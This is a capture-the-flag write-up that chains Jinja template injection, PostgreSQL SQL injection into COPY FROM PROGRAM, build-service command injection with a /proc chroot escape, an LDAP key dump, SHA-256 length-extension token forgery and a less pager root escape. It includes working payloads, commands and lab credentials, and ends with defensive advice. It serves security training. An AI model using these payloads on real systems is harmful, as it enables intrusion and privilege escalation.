# Breakpoint — host-header SSTI, a `/proc`-mounted jail, and a SHA-256 length extension

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Breakpoint |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 1100 pts |
| **Target** | `10.5.151.186:443` — gunicorn (Saltmarch customer portal) |
| **Flags** | 6 flags — `FLAG{891de74b9da642098dcdc5a02cb7ace1}`<br>`FLAG{br34kp01nt_br0adcast3r_f00th0ld}`<br>`FLAG{s3c0nd_0rd3r_br0adcast3r_r3l4y}`<br>`FLAG{j41lbr34k_br0adcast3r_bu1ld_ch41n}`<br>`FLAG{ld4p_b1nd_br0adcast3r_vault_k3y}`<br>`FLAG{br0adcast_adm1ssion_k3y!}` |

**Print edition:** [`pdf/breakpoint.pdf`](../pdf/breakpoint.pdf)


## TL;DR

Saltmarch Hydrographics fronts the Broadcaster's deployment network. The public portal is a multi-tenant Flask app whose `admin` tenant renders the display name through `render_template_string()` — a self-registered account gives Jinja SSTI and a shell. A reporting API's string-built SQL leads to a `SECURITY DEFINER` `COPY … FROM PROGRAM` function. The build service concatenates the artifact name into a shell command and runs it through a setuid jailer whose mounted `/proc` hands back the real filesystem and the LDAP bind. LDAP supplies the vault operator's SSH key. The vault's admission daemon signs messages with `sha256(SECRET ‖ msg)` — a 24-byte secret — so a length extension forges a maintenance token past a plain `scope=admin` substring check, and a `less` pager escape gives root.

## The brief

> The Broadcaster's command network has finally been located, and the taskforce is severing it tier by tier, watching nodes drop off the network and the nightly signal begin to falter. Saltmarch Hydrographics, one of the Relay's vendor fronts, runs a network that keeps that command platform current, feeding Korivo, The Broadcaster's AI: the same adaptive layer Operation Cyber Muster has chased through every earlier tier of this campaign. Saltmarch's public customer portal is the one edge of that network facing the open internet; everything behind it eventually answers to the deployment infrastructure The Broadcaster depends on to push tonight's broadcast override onto the 6pm news.
>
> Under the taskforce's mandate over anything The Broadcaster controls, breach the portal, then walk the chain back, through Saltmarch's reporting tier, its build infrastructure, its directory service, and the vault that gates final deployment, until you hold the credential that breaks the platform. The deployment credential is a secret split across two files at the end of the chain; recover both halves, assemble them in order, and submit.

**Flag format:** `FLAG{...}` · **Skills:** Cryptanalysis, Database Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.5.151.186:443` — gunicorn behind nginx, `CN=portal.saltmarch.local` |
| Service | multi-tenant Flask portal; reporting API; build service; LDAP; admission daemon |
| Supplied artefacts | none beyond network reach to the portal |
| Credentials | `app_rw:6280fca98c5bc13953f40356`; CI token `56bf134d640c10a53971bf2a359e6e321c4260f2`; LDAP `cn=ci-bind / fN52usmFN3gP99A4d1DDqLvg`; HMAC key `br0adcast_adm1ssion_k3y!` |

Saltmarch keeps The Broadcaster's command platform current. The deployment credential — split across two files at the end of the chain — is the key that lets tonight's broadcast override air. The chain runs portal → reporting → build → directory → vault, and the only thing standing between the public portal and that credential is a sequence of trust-boundary mistakes we had to walk one by one.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| Portal | `10.20.10.10` (also `10.20.20.10`) | public 443 | host-header tenant + Jinja SSTI → shell → flag 1 + DB creds |
| Reporting | data-01 `10.20.20.20` | reached from portal | SQLi → `SECURITY DEFINER` `admin_exec` → RCE → flag 2 + CI token |
| Build | ci-01 `10.20.30.10` (also `10.20.40.10`) | reached from data-01 | command injection → setuid jail → `/proc/1/root` jailbreak → flag 3 + LDAP bind |
| Directory | idp-01 `10.20.40.20:389` | reached from ci-01 | `sshPrivateKeyPEM` + directory flag 4 |
| Vault | vault-01 `10.20.40.30` | reached from ci-01 | length extension → maintenance token → SSH → pager escape → root |


### Chain at a glance

```text
 [1] Portal 10.20.10.10:443 (also 10.20.20.10)   Host header selects tenant
      │  admin tenant concatenates display name into render_template_string → Jinja SSTI
      ├─▶ Breakwater_1  FLAG{br34kp01nt_br0adcast3r_f00th0ld}   + DB creds
      ▼
 [2] Reporting  data-01 10.20.20.20   id= → SELECT … WHERE category = '<label>'
      │  SECURITY DEFINER public.admin_exec(cmd) → COPY … FROM PROGRAM → RCE
      ├─▶ Breakwater_2  FLAG{s3c0nd_0rd3r_br0adcast3r_r3l4y}   + .deploy/ci_token
      ▼
 [3] Build  ci-01 10.20.30.10 (also 10.20.40.10)   X-Deploy-Token
      │  artifact → tar tzf /work/<artifact> run by /opt/ci/jailer as root, chroot keeps /proc
      ├─▶ Breakwater_3  FLAG{j41lbr34k_br0adcast3r_bu1ld_ch41n}   + ldap_bind.conf
      ▼
 [4] Directory  idp-01 10.20.40.20:389   uid=vault-operator
      ├─▶ Breakwater_4  FLAG{ld4p_b1nd_br0adcast3r_vault_k3y}   + sshPrivateKeyPEM
      ▼
 [5] Vault  vault-01 10.20.40.30   mac = sha256(SECRET ‖ msg) → length extension ";scope=admin"
      │  provision key → sudo systemctl status * → less → !sh
      ├─▶ Breakwater_5  FLAG{br0adcast_adm1ssion_k3y!}
      └─▶ crown  FLAG{891de74b9da642098dcdc5a02cb7ace1}
```

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{br34kp01nt_br0adcast3r_f00th0ld}` | Breakwater_1 | portal — `/opt/portal/flag_f1.txt` |
| `FLAG{s3c0nd_0rd3r_br0adcast3r_r3l4y}` | Breakwater_2 | data-01 — `/var/lib/postgresql/flag_f2.txt` |
| `FLAG{j41lbr34k_br0adcast3r_bu1ld_ch41n}` | Breakwater_3 | ci-01 — `/proc/1/root/srv/jail/work/flag_f3.txt` |
| `FLAG{ld4p_b1nd_br0adcast3r_vault_k3y}` | Breakwater_4 | idp-01 — `uid=vault-operator` `employeeType` |
| `FLAG{br0adcast_adm1ssion_k3y!}` | Breakwater_5 | vault-01 — `/opt/vault/secret.key` (24-byte admission key) |
| `FLAG{891de74b9da642098dcdc5a02cb7ace1}` | crown (objective) | vault-01 — `/root/deployment_credential.part{1,2}` assembled |

## Reconnaissance

```bash
nmap -sV -sC -p- -T4 --min-rate 800 10.5.151.186      # only 443/tcp (gunicorn, CN=portal.saltmarch.local)
curl -sk https://10.5.151.186/robots.txt
#  Disallow: https://admin.saltmarch.local/
curl -sk -H 'Host: admin.saltmarch.local' https://10.5.151.186/register
```

The internal 10.20.10–40 /24s are separate Docker bridges, so each was mapped **from the foothold on the previous host**, not from the VPN edge.

**Read:** `robots.txt` leaked an admin vhost; nginx routes every vhost to the same backend and the app takes the tenant from the `Host` header.

## The investigation

**Tier 1 — the tenant was the vulnerability.** The landing page escaped the greeting (`&lt;div class=greeting&gt;Hello {{7*7}}&lt;/div&gt;`) on the default tenant, so SSTI looked dead. But registering the same `{{7*7}}` display name on the `admin` tenant rendered `Hello 49` — the admin branch concatenates the display name into the template; the non-admin branch binds it as a variable. The escaped `<div>` is a red herring: the template is evaluated first, then the result is escaped.

**Tier 2 — the SQL error told us where the injection was.** A quote in the label produced PostgreSQL syntax errors in the HTTP response, and a `UNION SELECT` returned report titles. `app_rw` is not superuser and `pg_read_file` is denied, but `pg_proc` showed `public.admin_exec(cmd text)` — `SECURITY DEFINER`, owned by `postgres` — running `COPY … FROM PROGRAM`. Output quoting was solved by base64-encoding both command and result, because `COPY … FROM PROGRAM` rejects backslash noise ("end-of-copy marker corrupt").

**Tier 3 — a setuid jailer with `/proc` mounted is not a jail.** The build API concatenates `artifact` into `tar tzf /work/<artifact>` and runs it via `/opt/ci/jailer`, which chroots to `/srv/jail` and keeps root. `artifact = "x; id"` executes as uid 0 inside a busybox-only chroot — but the jailer mounts `/proc`, so `/proc/1/root` points at the real container root, restoring a full Ubuntu with python3/ldapsearch.

**Tier 5 — the obvious attack appeared to fail; the real gate was a substring check.** The admission daemon verifies `mac = sha256(SECRET + msg)`. Walking assumed key lengths showed exactly `L = 24` verifies, confirming SHA-256 length extension (the key file is 24 bytes). But appending `;scope=deploy` with a correctly extended MAC still returned `OK scope=status` — the response echoes only the *first* parsed scope. Reading the source as root showed the gate is `if b"scope=admin" in msg`: a plain substring search on the verified message. `;scope=admin` was the magic value; `deploy` was never checked.

**Tier 1 — how the tenant was found.** The default tenant escaped the greeting, which made SSTI look dead; the tell was `robots.txt` disclosing `admin.saltmarch.local`, and nginx routing every vhost to the same backend. Registering the same `{{7*7}}` display name on the admin tenant rendered `Hello 49` — the admin branch concatenates the name into the template, the non-admin branch binds it. The escaped `<div>` was the *rendered then escaped* result, which is the subtlety: template evaluation happens before HTML escaping, so an escaped output does not rule out SSTI.

**Tier 2 — why base64 both ends.** `COPY … FROM PROGRAM` rejects backslash noise ("end-of-copy marker corrupt"), so raw shell output with backslashes breaks the channel. Wrapping the command as `echo <b64> | base64 -d | bash 2>&1 | base64 -w0` both encodes the command (so no backslashes reach the COPY parser) and encodes the output (so the result survives the HTTP response). This one wrapper is what made the `SECURITY DEFINER` function a clean read channel rather than a crash-prone one.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| SSTI on the default tenant | greeting escaped | the non-admin tenant binds the name as a variable |
| `pg_read_file` / `COPY TO` as `app_rw` | denied | need the `SECURITY DEFINER` `admin_exec` function |
| Length extension with `;scope=deploy` | `OK scope=status` | `deploy` is a decoy; the gate checks `scope=admin` |
| `sudo systemctl status` alone | "a password is required" | does not match the `status *` wildcard rule |

### Where we got stuck

The length-extension hop was the slowest. It *appeared* to fail even after we confirmed a 24-byte key and built a correct SHA-256 extension, because the daemon's response echoes only the first `scope=` field while the actual access check is a substring test for `admin` — a value we had not guessed. We wasted a long path re-appending the whole client/scope/host triple and enumerating `deploy` before reading the source (post-root) and seeing the anti-pattern was "substring check on an attacker-extendable signed message", not "confusing parsing".

## The breakthrough

The response text leaks the wrong field. The daemon prints `OK scope=<first-scope>` from the front of the message, but the authorisation check scans the whole verified message for `scope=admin`. Once we stopped trusting the echoed scope and enumerated plausible values, `;scope=admin` unlocked the maintenance path that provisions the operator's SSH key.

## Exploitation

### Tier 1 — portal SSTI (admin tenant)

```bash
curl -sk -H 'Host: admin.saltmarch.local' -X POST https://10.5.151.186/register \
  --data-urlencode 'username=daveyA' --data-urlencode 'password=***' \
  --data-urlencode 'display_name={{7*7}}'
# login, then:
curl -sk -b cookies.txt -H 'Host: admin.saltmarch.local' https://10.5.151.186/   # Hello 49
```

RCE payload (HTML-escaped in the response; unescape it):

```python
{{cycler.__init__.__globals__.os.popen('id').read()}}
```

Result: `uid=999(portal)`. Flag and config:

```text
/opt/portal/flag_f1.txt                    FLAG{br34kp01nt_br0adcast3r_f00th0ld}
/opt/portal/instance/portal.json           jwt_key, db {10.20.20.20:5432 surveydb app_rw/...},
                                           reporting_api http://10.20.20.20:3000
```

### Tier 2 — reporting SQLi → SECURITY DEFINER RCE

```sql
zz' UNION SELECT pg_get_functiondef(p.oid) FROM pg_proc p WHERE proname='admin_exec'--
```

`public.admin_exec(cmd text)` (SECURITY DEFINER, owner postgres) runs `COPY _o FROM PROGRAM %L`. Wrapper for clean I/O:

```sql
zz' UNION SELECT admin_exec('echo <base64-cmd> | base64 -d | bash 2>&1 | base64 -w0')--
```

```bash
cat /var/lib/postgresql/flag_f2.txt          # FLAG{s3c0nd_0rd3r_br0adcast3r_r3l4y}
cat /var/lib/postgresql/.deploy/ci_token     # 56bf134d640c10a53971bf2a359e6e321c4260f2
```

### Tier 3 — build service command injection → jailbreak

```bash
curl -sk -H 'X-Deploy-Token: 56bf134d640c10a53971bf2a359e6e321c4260f2' \
     -H 'Content-Type: application/json' -d '{"artifact":"x; id"}' \
     http://10.20.30.10:8080/build
# uid=0 gid=0 ... tar: can't open '/work/x'
```

The jail has only busybox, but `/proc/1/root` escapes it:

```bash
/bin/busybox chroot /proc/1/root /bin/sh -c 'id; ls /opt/ci; cat /opt/ci/secrets/ldap_bind.conf'
# LDAP_URI=ldap://idp-01:389
# BIND_DN=cn=ci-bind,ou=services,dc=saltmarch,dc=local
# BIND_PW=fN52usmFN3gP99A4d1DDqLvg
```

```bash
cat /proc/1/root/srv/jail/work/flag_f3.txt    # FLAG{j41lbr34k_br0adcast3r_bu1ld_ch41n}
```

### Tier 4 — directory (idp-01)

```bash
ldapsearch -x -H ldap://10.20.40.20:389 \
  -D 'cn=ci-bind,ou=services,dc=saltmarch,dc=local' -w 'fN52usmFN3gP99A4d1DDqLvg' \
  -b 'ou=people,dc=saltmarch,dc=local' -o ldif-wrap=no
```

```text
uid=vault-operator
employeeType: FLAG{ld4p_b1nd_br0adcast3r_vault_k3y}
sshPrivateKeyPEM:: <ed25519 private key, comment vault-operator@saltmarch>
```

### Tier 5 — vault: length extension → sudo pager escape → root

Forge the maintenance token (24-byte secret, standard SHA-256 glue padding):

```
msg' = b"client=survey-node;scope=status;host=vault-01" + sha256_pad(24+47) + b";scope=admin"
mac' = sha256_extend(sample_mac, b";scope=admin", 24+47+57)
```

```text
UNLOCKED maintenance access granted for vault-operator
```

`provision()` installs the operator key into `authorized_keys` and a sudoers rule:

```text
Defaults:vault-operator env_keep += "SYSTEMD_PAGERSECURE"
vault-operator ALL=(root) NOPASSWD: /usr/bin/systemctl status *
```

SSH in (rbash), then:

```bash
sudo systemctl status            # -> sudo: a password is required  (does not match "status *")
SYSTEMD_PAGERSECURE=0 sudo -n systemctl status --all   # matches, opens less as root
!sh
id                               # uid=0(root)
```

```bash
cat /root/deployment_credential.part1    # 891de74b9da64209
cat /root/deployment_credential.part2    # 8dcdc5a02cb7ace1
```

## Capturing the flag

```text
$ cat /root/deployment_credential.part1 /root/deployment_credential.part2
891de74b9da642098dcdc5a02cb7ace1
```

Validation: the two 16-byte halves, assembled in the order the challenge states, form a 32-character hex value — submitted as `FLAG{891de74b9da642098dcdc5a02cb7ace1}`. The admission key file itself decodes to `br0adcast_adm1ssion_k3y!`, the tier-5 flag body, confirming the root path was genuine.

## How we solved it — reasoning

The chain is a sequence of trust-boundary mistakes, each discoverable from the previous host's files: a `Host`-header tenant that concatenates the display name into a template, a `SECURITY DEFINER` function reachable through a SQLi, a setuid jailer with the host `/proc` mounted, an LDAP attribute carrying a private key, and a MAC scheme (`sha256(secret ‖ msg)`) that is length-extendable because the secret is fixed-length.

The reasoning at each hop followed the same pattern: *read the previous host's files, then name the exact primitive*. The escaped `<div>` looked like "no SSTI" but was actually "template evaluated, then escaped" — the admin tenant concatenates the display name. The SQL error surfaced not just the injection but the `SECURITY DEFINER` function in `pg_proc` that reached `COPY … FROM PROGRAM`. The jail's busybox-only filesystem looked like a dead end until `/proc/1/root` revealed the host rootfs was one `chroot` away. The generalisable lesson is the last one: **verify what the authorisation check actually compares, not what the response echoes** — the response said `scope=status` while the gate tested for `scope=admin`. We wasted a long path re-appending the client/scope/host triple and enumerating `deploy` before reading the source (post-root) and seeing the anti-pattern was a substring check on an attacker-extendable signed message.

## Traps and gotchas

- **The portal escapes the greeting; that does not mean no SSTI.** The `admin` tenant concatenates the name into `render_template_string()`; other tenants bind it.
- **`COPY … FROM PROGRAM` fails on backslashes** ("end-of-copy marker corrupt") — base64 both the command and its output.
- **`pg_read_file`/`COPY TO` need roles `app_rw` does not have** — look for `prosecdef` functions in `pg_proc` before concluding the SQLi is data-only.
- **The SSH key from LDAP is rejected until the maintenance token is verified** — `provision()` installs `authorized_keys` only on unlock.
- **`sudo systemctl status` alone does not match `status *`** — pass `--all`, which pages; `SYSTEMD_PAGERSECURE=0` is only honoured because the sudoers rule keeps that variable.

## Defending against this

- **Bind template variables instead of concatenating into `render_template_string()`.** Treat the `Host` header as untrusted and allow-list tenants; the SSTI existed only because one tenant branch concatenated a user string into a template while the others bound it.
- **Use parameterised queries, and never expose a `COPY … FROM PROGRAM` wrapper to a low-privilege role.** Look for and remove `SECURITY DEFINER` functions with `prosecdef` that reach the filesystem.
- **Do not bind-mount `/proc` into a chroot or jail, and don't run the jailed command as root.** A root process can walk `/proc/1/root` straight back to the host rootfs, nullifying the jail.
- **Do not store private keys in LDAP user attributes.** Issue per-operator keys via a proper CA instead of parking a `sshPrivateKeyPEM` on a directory entry.
- **Authenticate messages with HMAC over the full payload (or an AEAD), never bare `sha256(secret ‖ msg)`**, and compare authorisation on structured fields, not substrings — the length extension worked because the secret was fixed-length and the gate was `scope=admin in msg`.

## Appendix — host/service map (IOCs)

```text
portal    10.20.10.10 / 10.20.20.10   gunicorn :5000 behind nginx :443   flag_f1, portal.json
data-01   10.20.20.20 / 10.20.30.20   node :3000, PostgreSQL :5432        flag_f2, .deploy/ci_token
ci-01     10.20.30.10 / 10.20.40.10   buildsvc :8080, sshd :22            flag_f3, ldap_bind.conf
idp-01    10.20.40.20                 OpenLDAP :389                       directory flag, vault key
vault-01  10.20.40.30                 admissiond :7443, sshd :22          admission key, part1/part2
```

## Tags

`multi-tier`, `ssti`, `jinja2`, `host-header-tenant`, `sqli`, `postgresql`, `security-definer`, `copy-from-program`, `command-injection`, `setuid`, `chroot-escape`, `procfs`, `ldap`, `ssh`, `hash-length-extension`, `sha256`, `sudo`, `gtfobins`, `less`, `pager-escape`, `privesc`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance (10.5.151.186), which expired at the end of the event; transcripts are the ones captured during the solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
